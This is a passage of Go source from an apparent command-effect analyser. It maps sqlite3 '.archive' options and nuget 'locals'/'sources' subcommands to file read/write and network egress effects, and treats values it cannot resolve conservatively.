			return b.String(), i + 1, true
		}
		b.WriteByte(s[i])
		i++
	}
	return "", i, false
}

// isSQLSpace reports whether b is SQL whitespace.
func isSQLSpace(b byte) bool {
	return b == ' ' || b == '\t' || b == '\n' || b == '\r'
}

// isSQLIdentByte reports whether b can continue an SQL identifier.
func isSQLIdentByte(b byte) bool {
	return b == '_' || (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b >= 0x80
}

// sqlite3ArchiveEffects lowers `.archive`'s argument grammar (also the tail of
// -A): the archive write target is -f/--file's FILE (or the default open
// database when absent), a listing reads it, and -n/--dryrun performs neither.
func sqlite3ArchiveEffects(tokens []Arg, db Arg, cmdAtom engine.Atom, rule string) ([]engine.Effect, []engine.Derivation) {
	var (
		create, update, insert, remove, list, extract, dryrun bool
		fileArg, dirArg                                       Arg
		hasFile, hasDir                                       bool
		members                                               []Arg
	)
	takeVal := func(i *int) Arg {
		if *i+1 < len(tokens) {
			*i = *i + 1
			return tokens[*i]
		}
		// A missing value is unknown, not a concrete database path.
		return Arg{}
	}
	for i := 0; i < len(tokens); i++ {
		a := tokens[i]
		if !a.Literal {
			// An unknown archive-mode word may select any of the modes below:
			// degrade to ⊤ rather than dropping or guessing the operation.
			e, d := sqlite3TopEffect(cmdAtom, a, rule)
			return []engine.Effect{e}, []engine.Derivation{d}
		}
		v := a.Value
		if v == "" {
			continue
		}
		switch {
		case strings.HasPrefix(v, "--"):
			name, val, hasVal := v, "", false
			if k := strings.IndexByte(v, '='); k >= 0 {
				name, val, hasVal = v[:k], v[k+1:], true
			}
			switch name {
			case "--create":
				create = true
			case "--update":
				update = true
			case "--insert":
				insert = true
			case "--remove":
				remove = true
			case "--list":
				list = true
			case "--extract":
				extract = true
			case "--dryrun":
				dryrun = true
			case "--verbose", "--glob":
			case "--file", "--append":
				if hasVal {
					fileArg = Arg{Value: val, Literal: true, Pos: a.Pos}
				} else {
					fileArg = takeVal(&i)
					if fileArg.Pos == (engine.SourceLoc{}) {
						fileArg.Pos = a.Pos
					}
				}
				hasFile = true
			case "--directory":
				if hasVal {
					dirArg = Arg{Value: val, Literal: true, Pos: a.Pos}
				} else {
					dirArg = takeVal(&i)
					if dirArg.Pos == (engine.SourceLoc{}) {
						dirArg.Pos = a.Pos
					}
				}
				hasDir = true
			}
		case strings.HasPrefix(v, "-") && len(v) > 1:
			cluster := v[1:]
			for k := 0; k < len(cluster); k++ {
				switch cluster[k] {
				case 'c':
					create = true
				case 'u':
					update = true
				case 'i':
					insert = true
				case 'r':
					remove = true
				case 't':
					list = true
				case 'x':
					extract = true
				case 'n':
					dryrun = true
				case 'v', 'g':
				case 'f', 'a':
					if attached := cluster[k+1:]; attached != "" {
						fileArg = Arg{Value: attached, Literal: true, Pos: a.Pos}
					} else {
						fileArg = takeVal(&i)
						if fileArg.Pos == (engine.SourceLoc{}) {
							fileArg.Pos = a.Pos
						}
					}
					hasFile = true
					k = len(cluster)
				case 'C':
					if attached := cluster[k+1:]; attached != "" {
						dirArg = Arg{Value: attached, Literal: true, Pos: a.Pos}
					} else {
						dirArg = takeVal(&i)
						if dirArg.Pos == (engine.SourceLoc{}) {
							dirArg.Pos = a.Pos
						}
					}
					hasDir = true
					k = len(cluster)
				}
			}
		default:
			// A non-option word is an archive member: a file the create/update/
			// insert modes read, or a name filter the other modes match.
			members = append(members, a)
		}
	}
	if dryrun {
		return nil, nil
	}
	archive := db
	if hasFile {
		archive = fileArg
	}
	var out []engine.Effect
	var ders []engine.Derivation
	add := func(e engine.Effect, d engine.Derivation) {
		out = append(out, e)
		ders = append(ders, d)
	}
	switch {
	case extract:
		// Extraction reads the archive and writes the members it extracts into
		// the destination directory (the working directory by default), never
		// the archive file itself.
		re, rd := sqlite3ReadFileEffect(cmdAtom, archive)
		add(re, rd)
		dest := Arg{Value: ".", Literal: true, Pos: db.Pos}
		if hasDir {
			dest = dirArg
		}
		e, d := sqlite3WriteTargetEffect(cmdAtom, dest, rule)
		add(e, d)
	case list:
		if archive.Literal && archive.Value == "" {
			return nil, nil
		}
		e, d := sqlite3FileEffect(cmdAtom, engine.KindFSRead, archive, rule)
		add(e, d)
	case create || update || insert || remove:
		e, d := sqlite3WriteTargetEffect(cmdAtom, archive, rule)
		add(e, d)
		if create || update || insert {
			// The members are the files the archive is built or updated from;
			// remove/list only match their names.
			for _, m := range members {
				re, rd := sqlite3ReadFileEffect(cmdAtom, m)
				add(re, rd)
			}
		}
	}
	return out, ders
}

func sqlite3WriteTargetEffect(cmdAtom engine.Atom, target Arg, rule string) (engine.Effect, engine.Derivation) {
	if !target.Literal || target.Value == "" {
		return sqlite3TopEffect(cmdAtom, target, rule)
	}
	return sqlite3WriteEffect(cmdAtom, target, rule)
}

// sqlite3ReadFileEffect lowers a read of a dot-command's operand.
func sqlite3ReadFileEffect(cmdAtom engine.Atom, target Arg) (engine.Effect, engine.Derivation) {
	return sqlite3FileEffect(cmdAtom, engine.KindFSRead, target, "sqlite3 dot-command read")
}

// sqlite3FileEffect lowers one file effect of the given kind over a target.
func sqlite3FileEffect(cmdAtom engine.Atom, kind engine.EffectKind, target Arg, rule string) (engine.Effect, engine.Derivation) {
	scope := engine.ScopeOf(target.Value)
	if !target.Literal {
		scope = engine.ScopeTop()
	}
	e := engine.Effect{
		Kind:       kind,
		Target:     scope,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: kb.DefaultReversible(kind),
	}
	atoms := []engine.Atom{cmdAtom}
	if target.Value != "" {
		atoms = append(atoms, operandAtom(target.Value, target.Pos))
	}
	return e, derive(e, atoms, rule)
}

// sqlite3WriteEffect lowers one write with a concrete operand.
func sqlite3WriteEffect(cmdAtom engine.Atom, target Arg, rule string) (engine.Effect, engine.Derivation) {
	e := engine.Effect{
		Kind:      engine.KindFSWrite,
		Target:    engine.ScopeOf(target.Value),
		Mode:      engine.ModeDirect,
		Certainty: engine.CertaintyCertain,
	}
	atoms := []engine.Atom{cmdAtom, operandAtom(target.Value, target.Pos)}
	return e, derive(e, atoms, rule)
}

// sqlite3TopEffect widens one unbounded SQL channel to ⊤.
func sqlite3TopEffect(cmdAtom engine.Atom, source Arg, rule string) (engine.Effect, engine.Derivation) {
	e := topEffect(engine.ModeDirect)
	atoms := []engine.Atom{cmdAtom}
	if source.Value != "" {
		atoms = append(atoms, operandAtom(source.Value, source.Pos))
	}
	return e, derive(e, atoms, rule)
}

// nugetValueOptions are nuget CLI options that consume a following value word
// in the locals/sources grammar.
var nugetValueOptions = map[string]bool{
	"-configfile": true, "-source": true, "-name": true, "-username": true,
	"-password": true, "-outputdirectory": true, "-packagesdirectory": true,
	"-version": true, "-verbosity": true, "-format": true, "-msbuildpath": true,
	"-fallbacksource": true, "-symbolsource": true, "-symbolpackageformat": true,
	"-apikey": true, "-timeout": true,
}

// nugetSpecialEffects lowers nuget's two-word `locals` and `sources`
// subcommands (Issue 46), whose effects depend on the verb/options rather
// than a single flat positional row: `locals ... -clear` clears caches,
// `-list` reads them; `sources add|remove|enable|disable|update` rewrites
// NuGet.Config, while `sources list` reads it. handled is false for every
// other nuget invocation, so normal binding applies.
func nugetSpecialEffects(cmd *kb.Command, argv []Arg, cmdAtom engine.Atom, callLoc engine.SourceLoc) ([]engine.Effect, []engine.Derivation, []string, bool) {
	if cmd == nil || cmd.Name != "nuget" {
		return nil, nil, nil, false
	}
	subIdx := -1
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		if !a.Literal {
			// A dynamic word ahead of the subcommand is the subcommand itself
			// (`nuget "$V" sources`): the invocation is not one of the two
			// two-word forms, so it falls back to the row's fail-closed
			// binding rather than being read as a later literal word.
			return nil, nil, nil, false
		}
		v := a.Value
		name, hasVal := v, false
		if k := strings.IndexByte(v, '='); k >= 0 {
			name, hasVal = v[:k], true
		}
		if nugetValueOptions[strings.ToLower(name)] && !hasVal {
			i++ // skip the option's value
			continue
		}
		if strings.HasPrefix(v, "-") {
			continue
		}
		subIdx = i
		break
	}
	if subIdx < 0 {
		return nil, nil, nil, false
	}
	switch argv[subIdx].Value {
	case "locals":
		effs, ds, specs := nugetLocalsEffects(argv[subIdx+1:], cmdAtom, callLoc)
		return effs, ds, specs, true
	case "sources":
		effs, ds, specs := nugetSourcesEffects(cmd, argv[subIdx+1:], cmdAtom, callLoc)
		return effs, ds, specs, true
	}
	return nil, nil, nil, false
}

// nugetLocalsEffects lowers `nuget locals <cache…> -clear|-list`: -clear is a
// cache write/delete, otherwise the form is a read.
func nugetLocalsEffects(rest []Arg, cmdAtom engine.Atom, callLoc engine.SourceLoc) ([]engine.Effect, []engine.Derivation, []string) {
	clear := false
	var caches []Arg
	for i := 0; i < len(rest); i++ {
		a := rest[i]
		if !a.Literal {
			caches = append(caches, a)
			continue
		}
		name := a.Value
		hasVal := false
		if k := strings.IndexByte(name, '='); k >= 0 {
			name, hasVal = name[:k], true
		}
		if strings.EqualFold(name, "-clear") || strings.EqualFold(name, "--clear") {
			clear = true
			continue
		}
		if nugetValueOptions[strings.ToLower(name)] && !hasVal {
			i++
			continue
		}
		if strings.HasPrefix(name, "-") {
			continue
		}
		caches = append(caches, a)
	}
	scope := argsScope(caches, false)
	if len(caches) == 0 {
		scope = engine.ScopeTop()
	}
	kind, rule := engine.KindFSRead, "fs.read"
	if clear {
		kind, rule = engine.KindFSWrite, "fs.write"
	}
	e, d := nugetEffect(cmdAtom, kind, scope, caches, rule)
	return []engine.Effect{e}, []engine.Derivation{d}, []string{"locals"}
}

// nugetSourcesEffects lowers `nuget sources <verb>`: add/remove/enable/disable/
// update write NuGet.Config (or -ConfigFile's path); list reads it. A -Source
// value is a network destination when it passes the host grammar.
//
// A verb the analysis could not read (`nuget sources "$V"`) is an unknown
// verb, handled like every other non-list spelling: a config write. It must
// never share the bare form's empty spelling and be read as `list` — a
// dynamic `add` would then lose its NuGet.Config write (no-silent-miss).
func nugetSourcesEffects(cmd *kb.Command, rest []Arg, cmdAtom engine.Atom, callLoc engine.SourceLoc) ([]engine.Effect, []engine.Derivation, []string) {
	verb := ""
	verbDynamic := false
	configFile := Arg{Value: "NuGet.Config", Literal: true, Pos: callLoc}
	var sources []Arg
	for i := 0; i < len(rest); i++ {
		a := rest[i]
		if !a.Literal {
			if verb == "" {
				verbDynamic = true
			}
			continue
		}
		name, val, hasVal := a.Value, "", false
		if k := strings.IndexByte(a.Value, '='); k >= 0 {
			name, val, hasVal = a.Value[:k], a.Value[k+1:], true
		}
		lower := strings.ToLower(name)
		switch {
		case lower == "-configfile" || lower == "--configfile":
			if hasVal {
				configFile = Arg{Value: val, Literal: true, Pos: a.Pos}
			} else if i+1 < len(rest) {
				i++
				configFile = rest[i]
				configFile.Pos = withFile(configFile.Pos, callLoc.File)
			}
		case lower == "-source" || lower == "--source":
			if hasVal {
				sources = append(sources, Arg{Value: val, Literal: true, Pos: a.Pos})
			} else if i+1 < len(rest) {
				i++
				sources = append(sources, rest[i])
			}
		case nugetValueOptions[lower] && !hasVal:
			i++
		case strings.HasPrefix(name, "-"):
			// a flag (e.g. -NonInteractive, -ForceEnglishOutput)
		default:
			if verb == "" {
				verb = a.Value
			}
		}
	}
	// Only the literal `list` and the bare form read the file. Every other
	// spelling writes it, including a verb word the analysis could not read.
	write := true
	if !verbDynamic {
		switch strings.ToLower(verb) {
		case "list", "":
			write = false
		}
	}
	var out []engine.Effect
	var ders []engine.Derivation
	scope := engine.ScopeOf(configFile.Value)
	if !configFile.Literal || configFile.Value == "" {
		scope = engine.ScopeTop()
	}
	kind, rule := engine.KindFSRead, "fs.read"
	if write {
		kind, rule = engine.KindFSWrite, "fs.write"
	}
	e, d := nugetEffect(cmdAtom, kind, scope, []Arg{configFile}, rule)
	out, ders = append(out, e), append(ders, d)
	for _, s := range sources {
		if !s.Literal {
			// A non-literal -Source still names the destination the command
			// contacts; only its identity is unknown, so report an arbitrary
			// egress rather than dropping the network effect.
			ne, nd := nugetEffect(cmdAtom, engine.KindNetEgress, engine.ScopeTop(), []Arg{s}, "net.egress")
			out, ders = append(out, ne), append(ders, nd)
			continue
		}
		if s.Value == "" {
			continue
		}
		eg, keep := engine.FilterEgressTargets(engine.ScopeOf(s.Value), lenientHostDialect(cmd))
		if !keep {
			continue
		}
		ne, nd := nugetEffect(cmdAtom, engine.KindNetEgress, eg, []Arg{s}, "net.egress")
		out, ders = append(out, ne), append(ders, nd)
	}
	return out, ders, []string{"sources"}
}

// nugetEffect builds one nuget subcommand effect plus its derivation.
func nugetEffect(cmdAtom engine.Atom, kind engine.EffectKind, target engine.Scope, operands []Arg, rule string) (engine.Effect, engine.Derivation) {
	e := engine.Effect{
		Kind:       kind,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: kb.DefaultReversible(kind),
	}
	atoms := []engine.Atom{cmdAtom}
	for _, op := range operands {
		if op.Value != "" {
			atoms = append(atoms, operandAtom(op.Value, op.Pos))
		}
	}
	return e, derive(e, atoms, rule)
}

// unknownHas reports whether the unrecognized-token list carries a bare
// option spelling.
func unknownHas(unknown []string, want string) bool {
	for _, u := range unknown {
		if u == want {
			return true
		}
	}
	return false
}
